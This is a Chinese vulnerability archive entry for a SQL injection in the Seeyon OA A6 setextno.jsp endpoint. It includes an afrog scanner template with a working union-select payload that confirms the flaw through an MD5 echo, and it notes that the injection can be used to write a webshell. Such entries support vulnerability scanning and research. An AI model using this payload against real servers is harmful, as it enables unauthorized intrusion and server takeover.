---
title: 'seeyon-a6-setextno-sql-inject: 致远OA A6 setextno.jsp SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 致远
product: 致远OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a6-setextno-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/pnDwm0zDU9qJPQI_-ZoJQXytEHXeu2tuTrn0Vn06e0W1kVf6DInwvVuYLLWli--TMsdZp8Ba59r7GOumHSre-X7xLg9W_hO8wEZnr0st4WE-RYFi7uhRU8pzhg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-setextno.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://www.hackjie.com/docs/3300.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://cloud.tencent.com/developer/article/2437234
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://www.pa55w0rd.online/yyoa/
- https://comate.baidu.com/zh/page/q05kca2iu69
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Seeyon_OA_A6_setextno.jsp_SQL_injection.json
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
---

# seeyon-a6-setextno-sql-inject: 致远OA A6 setextno.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pnDwm0zDU9qJPQI_-ZoJQXytEHXeu2tuTrn0Vn06e0W1kVf6DInwvVuYLLWli--TMsdZp8Ba59r7GOumHSre-X7xLg9W_hO8wEZnr0st4WE-RYFi7uhRU8pzhg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：致远OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致远OA A6 setextno.jsp 存在sql注入漏洞，并可以通过注入写入webshell文件控制服务器title="致远A8+协同管理软件.A6"

## PoC

```yaml
id: seeyon-a6-setextno-sql-inject

info:
  name: 致远OA A6 setextno.jsp SQL注入漏洞
  author: zan8in
  severity: high
  description: |
    致远OA A6 setextno.jsp 存在sql注入漏洞，并可以通过注入写入webshell文件控制服务器
    title="致远A8+协同管理软件.A6"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /yyoa/ext/trafaxserver/ExtnoManage/setextno.jsp?user_ids=(99999) union all select 1,2,(md5(168)),4#
    expression: response.status == 200 && response.body.bcontains(b'006f52e9102a8d3be2fe5614f42ba989')
expression: r0()
```

独立文件：[`pocs/2025/2025_seeyon-a6-setextno-sql-inject-致远oa-a6-setextno-jsp-sql注入漏洞.yaml`](../../pocs/2025/2025_seeyon-a6-setextno-sql-inject-致远oa-a6-setextno-jsp-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-a6-setextno-sql-inject.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-setextno.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
- https://www.hackjie.com/docs/3300.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://cloud.tencent.com/developer/article/2437234
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://www.pa55w0rd.online/yyoa/
- https://comate.baidu.com/zh/page/q05kca2iu69
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Seeyon_OA_A6_setextno.jsp_SQL_injection.json
- https://www.cnblogs.com/AtesetEnginner/p/12106741.html
